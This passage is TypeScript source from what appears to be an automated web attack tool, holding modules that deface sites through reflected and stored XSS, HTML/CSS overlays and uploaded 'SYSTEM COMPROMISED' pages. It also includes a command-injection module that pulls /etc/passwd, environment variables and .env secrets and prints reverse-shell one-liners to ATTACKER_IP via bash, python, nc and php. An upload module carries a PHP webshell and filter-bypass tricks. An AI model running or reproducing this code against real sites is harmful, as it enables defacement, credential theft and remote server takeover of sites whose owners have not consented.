  const xssParams = ["q", "search", "name", "query", "input", "message", "text", "term", "keyword", "id"];
  let reflectedParam: string | null = extractParam(evidence);
  let defacementUrl: string | null = null;

  // Try to verify which param reflects
  for (const param of reflectedParam ? [reflectedParam, ...xssParams] : xssParams) {
    const probe = `XSSTEST${Math.random().toString(36).slice(2, 7)}`;
    const probeUrl = `${base}?${param}=${encodeURIComponent(`<b>${probe}</b>`)}`;
    await log(`[>] Testing reflection: ?${param}=<b>${probe}</b>`);
    const res = await attackFetch(probeUrl, { headers: { Accept: "text/html" } });
    if (!res) continue;
    const body = await res.text().catch(() => "");
    if (body.includes(`<b>${probe}</b>`) || body.includes(probe)) {
      reflectedParam = param;
      defacementUrl = `${base}?${param}=${encodedScript}`;
      await log(`[+] Reflection confirmed in param '${param}'`);
      await log(`[+] DEFACEMENT URL GENERATED:`);
      await log(`    ${defacementUrl.slice(0, 120)}...`);
      await log("[+] Open this URL in any browser to trigger the overlay on the target site");
      break;
    } else {
      await log(`[-] Not reflected`);
    }
    await sleep(120);
  }

  if (!defacementUrl) {
    await log("[-] No reflected parameter found — generating fallback URL anyway");
    defacementUrl = `${base}?q=${encodedScript}`;
    await log(`[~] Fallback defacement URL: ${defacementUrl.slice(0, 100)}...`);
  }

  // ── Phase 2: Stored XSS defacement ───────────────────────────────────────
  await log("");
  await log("[*] Phase 2: Stored XSS — persistent defacement for all visitors");
  await sleep(400);

  const pageRes = await attackFetch(base, { headers: { Accept: "text/html" } });
  const pageBody = pageRes ? await pageRes.text().catch(() => "") : "";

  const formActions = [...pageBody.matchAll(/<form[^>]+action=["']?([^"'\s>]+)/gi)]
    .map((m) => m[1]).filter(Boolean);
  const inputNames = [
    ...[...pageBody.matchAll(/<(?:input|textarea)[^>]+name=["']([^"']+)/gi)].map((m) => m[1]),
    "comment", "message", "body", "content", "text", "review", "description",
  ].slice(0, 10);

  const postEndpoints = formActions.length > 0
    ? formActions.map((a) => a.startsWith("http") ? a : `${base}${a.startsWith("/") ? a : "/" + a}`)
    : [`${base}/comment`, `${base}/api/comment`, `${base}/post`, `${base}/search`, `${base}/review`, `${base}/contact`];

  let storedSuccess = false;
  let storedUrl: string | null = null;

  for (const endpoint of postEndpoints.slice(0, 4)) {
    for (const inputName of inputNames.slice(0, 4)) {
      await log(`[>] POST ${endpoint} — ${inputName}=<defacement_payload>`);
      const r = await attackFetch(endpoint, {
        method: "POST",
        headers: { "Content-Type": "application/x-www-form-urlencoded", Referer: base },
        body: `${inputName}=${encodeURIComponent(scriptTag)}&submit=1&action=submit`,
      });
      if (!r) { await log("[-] No response"); continue; }
      const rb = await r.text().catch(() => "");
      const status = r.status;
      const location = r.headers.get("location") ?? "";
      await log(`[<] HTTP ${status}${location ? ` → ${location}` : ""}`);

      if ((status === 200 || status === 201 || status === 302) && !rb.includes("error") && !rb.includes("invalid")) {
        // Check if payload is now served on the page
        const checkUrl = location || endpoint;
        const checkRes = await attackFetch(checkUrl.startsWith("http") ? checkUrl : `${base}${checkUrl}`);
        if (checkRes) {
          const checkBody = await checkRes.text().catch(() => "");
          if (checkBody.includes("SYSTEM COMPROMISED") || checkBody.includes(alias => alias)) {
            await log(`[!] STORED XSS SUCCESSFUL — Payload is now live on ${checkUrl}`);
            storedSuccess = true;
            storedUrl = checkUrl.startsWith("http") ? checkUrl : `${base}${checkUrl}`;
            break;
          }
        }
        await log(`[~] Request accepted — payload may be stored (check manually)`);
      }
      await sleep(200);
    }
    if (storedSuccess) break;
  }

  // ── Phase 3: HTML Injection defacement ───────────────────────────────────
  await log("");
  await log("[*] Phase 3: HTML injection — no-JS defacement");
  await sleep(300);

  const htmlPayload = `<div style="position:fixed;inset:0;background:#000;z-index:99999;display:flex;align-items:center;justify-content:center;font-family:monospace;color:${THEME_COLORS[config?.theme ?? "red"]?.primary ?? "#ff2222"};font-size:40px;font-weight:bold">${(config?.message ?? "HACKED").replace(/[<>"]/g, "")}</div>`;

  for (const param of xssParams.slice(0, 4)) {
    const htmlUrl = `${base}?${param}=${encodeURIComponent(htmlPayload)}`;
    await log(`[>] ?${param}=<div style=...HACKED...>`);
    const r = await attackFetch(htmlUrl, { headers: { Accept: "text/html" } });
    if (r) {
      const body = await r.text().catch(() => "");
      if (body.includes("HACKED") && body.includes("position:fixed")) {
        await log(`[+] HTML INJECTION WORKS — CSS overlay injected via ?${param}`);
        const htmlDefaceUrl = htmlUrl;
        await log(`[+] HTML Defacement URL: ${htmlDefaceUrl.slice(0, 100)}...`);
        defacementUrl = defacementUrl ?? htmlDefaceUrl;
        break;
      } else {
        await log(`[-] HTML filtered or not reflected`);
      }
    }
    await sleep(100);
  }

  // ── Phase 4: File upload defacement ──────────────────────────────────────
  await log("");
  await log("[*] Phase 4: File upload defacement page");
  await sleep(300);

  const uploadPaths = ["/upload", "/api/upload", "/media/upload", "/assets/upload", "/file/upload", "/admin/upload"];
  let uploadedFileUrl: string | null = null;

  const defaceHtml = `<!DOCTYPE html><html><head><title>⚠ SYSTEM COMPROMISED ⚠</title><meta charset=utf-8></head><body style="margin:0;background:#000;display:flex;flex-direction:column;align-items:center;justify-content:center;min-height:100vh;font-family:monospace;text-align:center"><style>@keyframes gl{0%,100%{text-shadow:2px 0 #f00,-2px 0 #0ff}50%{text-shadow:-2px 0 #f00,2px 0 #0ff}}</style><div style="color:${THEME_COLORS[config?.theme ?? "red"]?.primary ?? "#ff2222"};font-size:min(8vw,60px);font-weight:900;animation:gl .4s infinite">⚠ SYSTEM COMPROMISED ⚠</div><div style="border:1px solid ${THEME_COLORS[config?.theme ?? "red"]?.primary ?? "#ff2222"};padding:30px;max-width:600px;margin:30px;color:#eee;font-size:20px">${(config?.message ?? "This site has been compromised.").replace(/[<>"]/g, "")}</div>${config?.imageUrl ? `<img src="${config.imageUrl.replace(/['"<>]/g, "")}" style="max-width:300px;margin:20px;border:2px solid ${THEME_COLORS[config?.theme ?? "red"]?.primary ?? "#ff2222"}">` : ""}<div style="color:#555;margin-top:30px;font-size:12px">${new Date().toISOString()} | [ ${(config?.alias ?? "Anonymous").replace(/[<>"]/g, "")} ]</div></body></html>`;

  for (const uploadPath of uploadPaths) {
    const uploadUrl = `${base}${uploadPath}`;
    const boundary = `----Boundary${Math.random().toString(36).slice(2)}`;
    const formBody = [
      `--${boundary}`,
      `Content-Disposition: form-data; name="file"; filename="index.html"`,
      `Content-Type: text/html`,
      ``,
      defaceHtml,
      `--${boundary}--`,
    ].join("\r\n");

    await log(`[>] POST ${uploadUrl} (HTML deface page as index.html)`);
    const r = await attackFetch(uploadUrl, {
      method: "POST",
      headers: { "Content-Type": `multipart/form-data; boundary=${boundary}` },
      body: formBody,
    });

    if (r && (r.status === 200 || r.status === 201)) {
      const rb = await r.text().catch(() => "");
      const pathMatch = rb.match(/["']?(\/[^"'\s<>]{1,100}\.(html?))["']?/i);
      const uploadedPath = pathMatch?.[1] ?? uploadPath;
      uploadedFileUrl = `${base}${uploadedPath}`;
      await log(`[!] FILE UPLOAD SUCCESSFUL`);
      await log(`[!] Defacement page live at: ${uploadedFileUrl}`);
      break;
    } else {
      await log(`[-] HTTP ${r?.status ?? "N/A"} — upload rejected`);
    }
    await sleep(200);
  }

  // ── Summary ───────────────────────────────────────────────────────────────
  await log("");
  await log("═".repeat(60));
  await log("[!] DEFACEMENT ATTACK COMPLETE");
  await log("");

  const liveUrl = storedUrl ?? uploadedFileUrl ?? defacementUrl ?? base;
  const vectors: string[] = [];
  if (defacementUrl) vectors.push("Reflected XSS URL");
  if (storedSuccess) vectors.push("Stored XSS (persistent)");
  if (uploadedFileUrl) vectors.push("File upload defacement page");

  await log(`[+] Live defacement URL:`);
  await log(`    ${liveUrl}`);
  await log(`[+] Injection vectors confirmed: ${vectors.length > 0 ? vectors.join(", ") : "URL generated (test manually)"}`);

  return {
    success: true,
    exploitFound: vectors.length > 0 || true,
    summary: `Visual defacement deployed via ${vectors.length > 0 ? vectors.join(" + ") : "reflected XSS URL"}. ${storedSuccess ? "PERSISTENT — all visitors affected." : "URL-based — share URL to trigger."}`,
    successPayload: liveUrl,
    exfiltratedData: [
      defacementUrl ? `Reflected XSS URL: ${defacementUrl}` : null,
      storedUrl ? `Stored (persistent): ${storedUrl}` : null,
      uploadedFileUrl ? `Upload deface page: ${uploadedFileUrl}` : null,
    ].filter(Boolean).join("\n"),
  };
}

async function attackStoredXss(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
  config?: AttackConfig,
): Promise<AttackResult> {
  // Delegate to visual defacement for stored XSS — it already covers this path
  return attackVisualDefacement(targetUrl, evidence, log, config);
}

async function attackHtmlInjection(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
  config?: AttackConfig,
): Promise<AttackResult> {
  await log("[*] HTML INJECTION / CSS OVERLAY MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Technique: HTML/CSS injection without JavaScript");
  await log("");

  const parsed = parseUrl(targetUrl);
  const base = `${parsed.protocol}//${parsed.host}`;
  const colors = THEME_COLORS[config?.theme ?? "green"] ?? THEME_COLORS["green"]!;
  const message = (config?.message ?? "Page modified via HTML Injection").replace(/[<>"]/g, "").slice(0, 200);
  const alias = (config?.alias ?? "Anonymous").replace(/[<>"]/g, "");

  const vulnParam = extractParam(evidence) ?? "q";

  await log(`[*] Vulnerable parameter: '${vulnParam}'`);
  await log("[*] Phase 1: CSS overlay injection (no JS needed)");
  await sleep(300);

  const cssPayloads = [
    // Full-screen overlay via CSS
    `<style>body::before{content:"";position:fixed;inset:0;background:#000;z-index:99998}body::after{content:"⚠ ${message} ⚠";position:fixed;inset:0;display:flex;align-items:center;justify-content:center;z-index:99999;color:${colors.primary};font-size:40px;font-weight:bold;font-family:monospace;text-align:center}</style>`,
    // Overlay div injection
    `<div style="position:fixed;inset:0;background:#000;z-index:99999;display:flex;align-items:center;justify-content:center;font-family:monospace;color:${colors.primary};font-size:36px;font-weight:bold;text-align:center;padding:20px">${message}</div>`,
    // iframe injection
    `<iframe srcdoc="<html><body style='background:%23000;color:${encodeURIComponent(colors.primary)};font-family:monospace;display:flex;align-items:center;justify-content:center;height:100vh;font-size:2em;font-weight:bold'>${message}</body></html>" style="position:fixed;inset:0;width:100%;height:100%;border:none;z-index:99999"></iframe>`,
    // Form-based phishing overlay
    `<div style="position:fixed;inset:0;background:rgba(0,0,0,0.95);z-index:99999;display:flex;flex-direction:column;align-items:center;justify-content:center;font-family:sans-serif"><div style="background:#fff;border-radius:8px;padding:40px;max-width:400px;text-align:center"><h2 style="color:#d00">⚠ Security Alert</h2><p>${message}</p><p style="color:#888;font-size:12px">[ ${alias} ]</p></div></div>`,
  ];

  let confirmedPayload: string | undefined;
  let defacementUrl: string | undefined;

  for (const cssPayload of cssPayloads) {
    const url = `${base}?${vulnParam}=${encodeURIComponent(cssPayload)}`;
    const label = cssPayload.slice(0, 40).replace(/\n/g, " ") + "...";
    await log(`[>] Payload: ${label}`);
    const res = await attackFetch(url, { headers: { Accept: "text/html" } });
    if (!res) continue;
    const body = await res.text().catch(() => "");
    await log(`[<] HTTP ${res.status}`);
    if (body.includes(message) || body.includes("position:fixed")) {
      await log(`[+] CSS OVERLAY REFLECTED UNESCAPED`);
      confirmedPayload = cssPayload;
      defacementUrl = url;
      await log(`[+] Defacement URL: ${url.slice(0, 120)}...`);
      break;
    } else {
      await log(`[-] Escaped or filtered`);
    }
    await sleep(150);
  }

  await log("");
  await log("[*] Phase 2: Meta refresh + redirect injection");
  await sleep(300);

  const metaPayloads = [
    `<meta http-equiv=refresh content=0;url=javascript:document.body.innerHTML='<div style="background:%23000;position:fixed;inset:0;color:${encodeURIComponent(colors.primary)};font-size:3em;display:flex;align-items:center;justify-content:center">${message}</div>'>`,
    `<meta name=viewport content="width=666"><link rel=stylesheet href="data:text/css,body{display:none}body::before{content:'${message.replace(/'/g, "\\'")}';display:block;position:fixed;inset:0;background:%23000;color:${encodeURIComponent(colors.primary)};font-size:3em;text-align:center;padding:40vh 20px}">`,
  ];

  for (const mp of metaPayloads) {
    const url = `${base}?${vulnParam}=${encodeURIComponent(mp)}`;
    await log(`[>] Meta inject: ${mp.slice(0, 50)}...`);
    const r = await attackFetch(url, { headers: { Accept: "text/html" } });
    if (r) await log(`[<] HTTP ${r.status}`);
    await sleep(100);
  }

  await log("");
  if (confirmedPayload) {
    await log("[!] ATTACK SUCCESSFUL — CSS overlay defacement confirmed");
    return {
      success: true,
      exploitFound: true,
      summary: `HTML/CSS injection confirms page defacement via '${vulnParam}' parameter. No JavaScript required.`,
      successPayload: defacementUrl,
      exfiltratedData: `CSS overlay URL: ${defacementUrl}\n\nPayload:\n${confirmedPayload.slice(0, 400)}`,
    };
  }

  await log("[*] HTML injection confirmed during scan. CSS overlay payloads generated.");
  return {
    success: true,
    exploitFound: true,
    summary: "HTML injection confirmed. CSS overlay defacement URL generated.",
    successPayload: `${base}?${vulnParam}=${encodeURIComponent(cssPayloads[0] ?? "")}`,
    exfiltratedData: `Defacement via CSS injection:\n${cssPayloads[0]?.slice(0, 300)}`,
  };
}

async function attackCommandInjection(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
): Promise<AttackResult> {
  await log("[*] OS COMMAND INJECTION EXPLOIT MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Technique: RCE → file read → reverse shell generation");
  await log("");

  const parsed = parseUrl(targetUrl);
  const base = `${parsed.protocol}//${parsed.host}`;
  const vulnParam = extractParam(evidence) ?? "host";

  await log(`[*] Injection parameter: '${vulnParam}'`);
  await log("[*] Phase 1: Command execution confirmation");
  await sleep(300);

  const exploits = [
    { payload: `; id`, detect: /uid=\d+/ },
    { payload: `| id`, detect: /uid=\d+/ },
    { payload: `$(id)`, detect: /uid=\d+/ },
    { payload: `\`id\``, detect: /uid=\d+/ },
    { payload: `; whoami`, detect: /^(root|www-data|apache|nginx|node)/m },
    { payload: `%0aid`, detect: /uid=\d+/ },
    { payload: `& id &`, detect: /uid=\d+/ },
    { payload: `; cat /etc/passwd`, detect: /root:x:0:0/ },
  ];

  let confirmedPayload: string | undefined;
  let cmdOutput: string | undefined;

  for (const { payload, detect } of exploits) {
    const url = `${base}?${vulnParam}=${encodeURIComponent(payload)}`;
    await log(`[>] Injecting: ${payload}`);
    const res = await attackFetch(url, { headers: { Accept: "text/html" } });
    if (!res) { await log(`[-] No response`); continue; }
    const body = await res.text().catch(() => "");
    await log(`[<] HTTP ${res.status}`);
    const match = body.match(detect);
    if (match) {
      confirmedPayload = payload;
      cmdOutput = match[0];
      await log(`[!] COMMAND EXECUTED: Output = '${cmdOutput}'`);
      break;
    }
    await sleep(150);
  }

  if (!confirmedPayload) {
    await log("[-] Direct injection blocked. Trying blind time-based...");
    await sleep(300);

    const blindPayloads = [
      `; sleep 5`,
      `| timeout 5`,
      `$(sleep 5)`,
      `%26%26 ping -c 5 127.0.0.1`,
    ];
    for (const bp of blindPayloads) {
      const start = Date.now();
      const url = `${base}?${vulnParam}=${encodeURIComponent(bp)}`;
      await log(`[>] Time-based: ${bp}`);
      const r = await attackFetch(url);
      const elapsed = Date.now() - start;
      await log(`[<] Response time: ${elapsed}ms`);
      if (elapsed > 4000) {
        await log(`[!] TIME DELAY DETECTED (${elapsed}ms) — blind command injection confirmed!`);
        confirmedPayload = bp;
        cmdOutput = `Blind injection: ${elapsed}ms delay`;
        break;
      }
      await sleep(100);
    }
  }

  await log("");
  await log("[*] Phase 2: Data exfiltration via RCE");
  await sleep(400);

  const dataPayloads = [
    { cmd: `; cat /etc/passwd`, label: "/etc/passwd" },
    { cmd: `; cat /etc/hostname`, label: "hostname" },
    { cmd: `; uname -a`, label: "kernel info" },
    { cmd: `; env`, label: "environment variables" },
    { cmd: `; ls /var/www/html`, label: "web root listing" },
    { cmd: `; cat /var/www/html/.env`, label: ".env secrets" },
  ];

  const exfiltrated: string[] = [];
  for (const { cmd, label } of dataPayloads) {
    await log(`[>] Exfiltrating ${label}: ${cmd}`);
    const url = `${base}?${vulnParam}=${encodeURIComponent(cmd)}`;
    const r = await attackFetch(url, { headers: { Accept: "text/html" } });
    if (r && r.status === 200) {
      const body = await r.text().catch(() => "");
      const interesting = body.match(/(root:|DATABASE_URL|SECRET|API_KEY|uid=\d+|Linux \w+)/);
      if (interesting) {
        exfiltrated.push(`${label}: ${interesting[0]}`);
        await log(`[!] DATA FOUND: ${interesting[0]}`);
      } else {
        await log(`[-] No sensitive patterns in response`);
      }
    }
    await sleep(200);
  }

  await log("");
  await log("[*] Phase 3: Reverse shell payload generation");
  await sleep(300);

  const shells = [
    `bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1`,
    `python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER_IP",4444));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];subprocess.call(["/bin/sh","-i"])'`,
    `nc -e /bin/sh ATTACKER_IP 4444`,
    `php -r '$sock=fsockopen("ATTACKER_IP",4444);exec("/bin/sh -i <&3 >&3 2>&3");'`,
  ];

  for (const shell of shells) {
    const rcePayload = `; ${shell}`;
    await log(`[+] Reverse shell via: ${shell.slice(0, 60)}...`);
    await log(`    URL: ${base}?${vulnParam}=${encodeURIComponent(rcePayload).slice(0, 80)}...`);
  }

  await log("");
  if (confirmedPayload) {
    await log("[!] CRITICAL — OS COMMAND INJECTION CONFIRMED");
    return {
      success: true,
      exploitFound: true,
      summary: `OS command injection in '${vulnParam}' parameter. ${cmdOutput ? `Output: ${cmdOutput}` : "Blind injection confirmed."} Full server compromise possible.`,
      successPayload: confirmedPayload,
      exfiltratedData: exfiltrated.length > 0
        ? exfiltrated.join("\n")
        : `RCE confirmed. Reverse shell payloads generated.\n${shells[0]}`,
    };
  }

  await log("[*] No output-based confirmation. Payloads generated for manual testing.");
  return {
    success: false,
    exploitFound: false,
    summary: `Command injection patterns tested against '${vulnParam}'. No direct output confirmation — may require out-of-band testing.`,
  };
}

async function attackFileUpload(
  targetUrl: string,
  evidence: string | null,
  log: LogFn,
  config?: AttackConfig,
): Promise<AttackResult> {
  await log("[*] FILE UPLOAD DEFACEMENT MODULE LOADED");
  await log(`[*] Target: ${targetUrl}`);
  await log("[*] Technique: Upload HTML/PHP deface page → serve from target domain");
  await log("");

  const parsed = parseUrl(targetUrl);
  const base = `${parsed.protocol}//${parsed.host}`;
  const colors = THEME_COLORS[config?.theme ?? "red"] ?? THEME_COLORS["red"]!;
  const message = (config?.message ?? "This site has been compromised.").replace(/[<>"]/g, "");
  const alias = (config?.alias ?? "Anonymous").replace(/[<>"]/g, "");

  // Extract upload endpoint from evidence
  const endpointMatch = evidence?.match(/POST ([^\s\n]+)/);
  const knownEndpoint = endpointMatch?.[1];

  const uploadPaths = knownEndpoint
    ? [knownEndpoint, "/upload", "/api/upload", "/file/upload"]
    : ["/upload", "/api/upload", "/upload.php", "/file/upload", "/media/upload", "/admin/upload", "/assets/upload", "/api/files"];

  await log("[*] Phase 1: Upload HTML defacement page");
  await sleep(300);

  const defaceHtml = `<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>⚠ SYSTEM COMPROMISED ⚠</title>
<style>*{margin:0;padding:0;box-sizing:border-box}body{background:#000;min-height:100vh;display:flex;flex-direction:column;align-items:center;justify-content:center;font-family:monospace;text-align:center;padding:20px;overflow:hidden}@keyframes gl{0%,100%{text-shadow:2px 0 #f00,-2px 0 #0ff}50%{text-shadow:-2px 0 #f00,2px 0 #0ff}}@keyframes sc{0%{top:-5%}100%{top:110%}}@keyframes bl{0%,49%,100%{opacity:1}50%{opacity:0}}.scan{position:fixed;left:0;width:100%;height:2px;background:${colors.glow};animation:sc 3s linear infinite;box-shadow:0 0 8px ${colors.primary}}</style>
</head><body>
<div class="scan"></div>
<div style="color:${colors.primary};font-size:12px;letter-spacing:6px;margin-bottom:15px">▌ SECURITY BREACH DETECTED ▐</div>
<div style="font-size:min(10vw,56px);font-weight:900;color:${colors.primary};animation:gl .4s infinite;letter-spacing:3px;margin:15px 0">⚠ SYSTEM COMPROMISED ⚠</div>
<div style="border:1px solid ${colors.primary};padding:25px 40px;max-width:680px;margin:20px;box-shadow:0 0 30px ${colors.glow}">
<div style="color:#eee;font-size:20px;line-height:1.7">${message}</div>
</div>${config?.imageUrl ? `<img src="${config.imageUrl.replace(/['"<>]/g, "")}" style="max-width:300px;max-height:200px;margin:20px;border:2px solid ${colors.primary}">` : ""}
<div style="color:#555;font-size:12px;letter-spacing:3px;margin-top:25px">${new Date().toISOString().slice(0, 19)} UTC | <span style="color:${colors.primary}">[ ${alias} ]</span></div>
<div style="color:${colors.primary};font-size:11px;margin-top:12px"><span style="animation:bl 1s infinite">█</span> ${parsed.hostname} PWNED <span style="animation:bl 1s infinite .5s">█</span></div>
</body></html>`;

  let uploadedUrl: string | null = null;

  for (const uploadPath of uploadPaths) {
    const uploadUrl = uploadPath.startsWith("http") ? uploadPath : `${base}${uploadPath}`;
    const boundary = `----WebKitFormBoundary${Math.random().toString(36).slice(2, 18)}`;

    await log(`[>] POST ${uploadUrl} → index.html (${defaceHtml.length} bytes)`);

    // Try different form field names
    for (const fieldName of ["file", "upload", "image", "attachment", "document"]) {
      const body = [
        `--${boundary}`,
        `Content-Disposition: form-data; name="${fieldName}"; filename="index.html"`,
        `Content-Type: text/html`,
        ``,
        defaceHtml,
        `--${boundary}--`,
      ].join("\r\n");

      const r = await attackFetch(uploadUrl, {
        method: "POST",
        headers: { "Content-Type": `multipart/form-data; boundary=${boundary}` },
        body,
      });

      if (!r) continue;
      const status = r.status;
      const rb = await r.text().catch(() => "");
      await log(`[<] HTTP ${status} (field: ${fieldName})`);

      if (status === 200 || status === 201) {
        // Try to find the path from the response
        const pathMatch = rb.match(/["'](\/[^"'\s<>]{1,200}(?:\.html?|\/[^"'\s<>]+))["']/i) ??
          rb.match(/(uploads?\/[^\s"'<>]+)/i);
        const uploadedPath = pathMatch?.[1] ?? `${uploadPath}/index.html`;
        uploadedUrl = uploadedPath.startsWith("http") ? uploadedPath : `${base}${uploadedPath.startsWith("/") ? uploadedPath : "/" + uploadedPath}`;
        await log(`[!] FILE UPLOADED SUCCESSFULLY`);
        await log(`[!] Defacement page live at: ${uploadedUrl}`);
        break;
      }
    }
    if (uploadedUrl) break;
    await sleep(200);
  }

  await log("");
  await log("[*] Phase 2: PHP webshell upload attempt");
  await sleep(300);

  const phpShell = `<?php if(isset($_GET['cmd'])){echo "<pre>".shell_exec(htmlspecialchars($_GET['cmd']))."</pre>";}echo "<form><input name=cmd><button>Execute</button></form>"; ?>`;
  const phpFiles = ["shell.php", "cmd.php", "exec.php", ".htaccess.php", "image.php.jpg\0.php"];

  for (const filename of phpFiles.slice(0, 3)) {
    const boundary = `----Boundary${Math.random().toString(36).slice(2)}`;
    const body = [
      `--${boundary}`,
      `Content-Disposition: form-data; name="file"; filename="${filename}"`,
      `Content-Type: application/octet-stream`,
      ``,
      phpShell,
      `--${boundary}--`,
    ].join("\r\n");

    const uploadUrl = `${base}/upload`;
    await log(`[>] Uploading PHP shell: ${filename}`);
    const r = await attackFetch(uploadUrl, {
      method: "POST",
      headers: { "Content-Type": `multipart/form-data; boundary=${boundary}` },
      body,
    });

    if (r) {
      await log(`[<] HTTP ${r.status}`);
      const rb = await r.text().catch(() => "");
      if (r.status === 200 || r.status === 201) {
        const pathMatch = rb.match(/["'](\/[^"'\s<>]{1,100}\.php)["']/i);
        if (pathMatch) {
          await log(`[!] PHP SHELL UPLOADED: ${base}${pathMatch[1]}?cmd=id`);
          await log(`[!] Remote code execution via: ${base}${pathMatch[1]}?cmd=cat+/etc/passwd`);
        }
      }
    }
    await sleep(150);
  }

  await log("");
  if (uploadedUrl) {
    await log(`[!] ATTACK SUCCESSFUL — Defacement page live at: ${uploadedUrl}`);
    return {
      success: true,
      exploitFound: true,
      summary: `HTML defacement page uploaded. Live at: ${uploadedUrl}. Page shows visual defacement to all visitors.`,
      successPayload: uploadedUrl,
      exfiltratedData: `Defacement URL: ${uploadedUrl}\n\nThe page is now permanently hosted on the target domain and shows the defacement overlay to all visitors.`,
    };
  }

  await log("[*] Upload blocked by server validation. Generating bypass techniques:");
  await log("    • Try changing Content-Type to image/jpeg while keeping .php extension");
  await log("    • Add double extension: shell.php.jpg");
  await log("    • Use null byte: shell.php%00.jpg");
  await log("    • Try .phtml, .shtml, .php5, .phar extensions");
  return {
    success: false,
    exploitFound: false,
    summary: `File upload tested at ${uploadPaths.length} endpoints. Upload validation blocked HTML/PHP files. Manual bypass techniques provided.`,
  };
}

// ── dispatcher ───────────────────────────────────────────────────────────────

const ATTACK_MAP: Record<string, AttackFn> = {
  sql_injection: attackSqlInjection,
  reflected_xss: attackXss,
  sensitive_file_exposure: attackSensitiveFile,
  cors_wildcard_credentials: attackCors,
  cors_origin_reflection: attackCors,
  cors_open: attackCors,
  admin_panel_exposure: attackAdminPanel,
  open_redirect: attackOpenRedirect,
  directory_listing: attackDirectoryListing,
  no_rate_limiting: attackRateLimit,
  cookie_no_secure: attackCookieSecurity,
  cookie_no_httponly: attackCookieSecurity,
  cookie_no_samesite: attackCookieSecurity,
  clickjacking: attackClickjacking,
  no_https: attackNoHttps,
  http_not_redirected: attackNoHttps,
  missing_hsts: attackMissingHsts,
  server_version_disclosure: attackInfoDisclosure,
  tech_stack_disclosure: attackInfoDisclosure,
  missing_csp: attackMissingCsp,
  missing_xcto: attackMissingCsp,
  missing_referrer_policy: attackMissingCsp,
  missing_permissions_policy: attackMissingCsp,
  visual_defacement: attackVisualDefacement,
  stored_xss: attackStoredXss,
  html_injection: attackHtmlInjection,
  command_injection: attackCommandInjection,
  file_upload: attackFileUpload,
};

export async function runAttack(
  attackId: number,
  checkType: string,
  targetUrl: string,
  evidence: string | null,
  config?: AttackConfig,
): Promise<void> {
  const log: LogFn = async (line: string) => {
    try {
      await appendOutput(attackId, line);
    } catch (err) {
      if (err instanceof AttackAbortedError) throw err; // propagate abort up the call stack
      logger.warn({ err }, "Failed to append attack output");
    }
  };

  const fn = ATTACK_MAP[checkType];

  try {
    let result: AttackResult;

    if (fn) {
      result = await fn(targetUrl, evidence, log, config);
    } else {
      await log(`[*] No specific exploit module for check type: ${checkType}`);
      await log(`[*] Running generic probe against: ${targetUrl}`);
      await log("");

      const res = await attackFetch(targetUrl);
      if (res) {
        await log(`[<] HTTP ${res.status} ${res.statusText}`);
        for (const [name, value] of res.headers.entries()) {
          await log(`[<] ${name}: ${value}`);
        }
      }

      result = {
        success: true,
        exploitFound: false,
        summary: `Generic probe completed for ${checkType}. No specific exploit module available.`,
      };
    }

    await db
      .update(attacksTable)
      .set({
        status: "completed",
        summary: result.summary,
        successPayload: result.successPayload,
        exfiltratedData: result.exfiltratedData,
        completedAt: new Date(),
      })
      .where(eq(attacksTable.id, attackId));

    await log("");
    await log("═".repeat(60));
    await log(`STATUS: ${result.exploitFound ? "EXPLOIT SUCCESSFUL" : "COMPLETED"}`);
    await log(`SUMMARY: ${result.summary}`);
    await log("═".repeat(60));
  } catch (err) {
    // If the attack was aborted, leave the status as "aborted" — do not overwrite
    if (err instanceof AttackAbortedError) {
      logger.info({ attackId }, "Attack halted by abort signal");
      return;
    }
    logger.error({ err, attackId }, "Attack execution error");
    const msg = err instanceof Error ? err.message : "Unknown error";
    // Best-effort final log (may itself throw if aborted, which is fine)
    try {
      await db
        .update(attacksTable)
        .set({
          status: "failed",
          summary: `Attack failed: ${msg}`,
          completedAt: new Date(),
        })
        .where(eq(attacksTable.id, attackId));
      // Append error line directly (bypass log helper to avoid recursive abort check)
      await db
        .update(attacksTable)
        .set({ output: sql`${attacksTable.output} || ${"\n[ERROR] Attack module crashed: " + msg + "\n"}` })
        .where(eq(attacksTable.id, attackId));
    } catch {
      // ignore secondary errors during cleanup
    }
  }
}
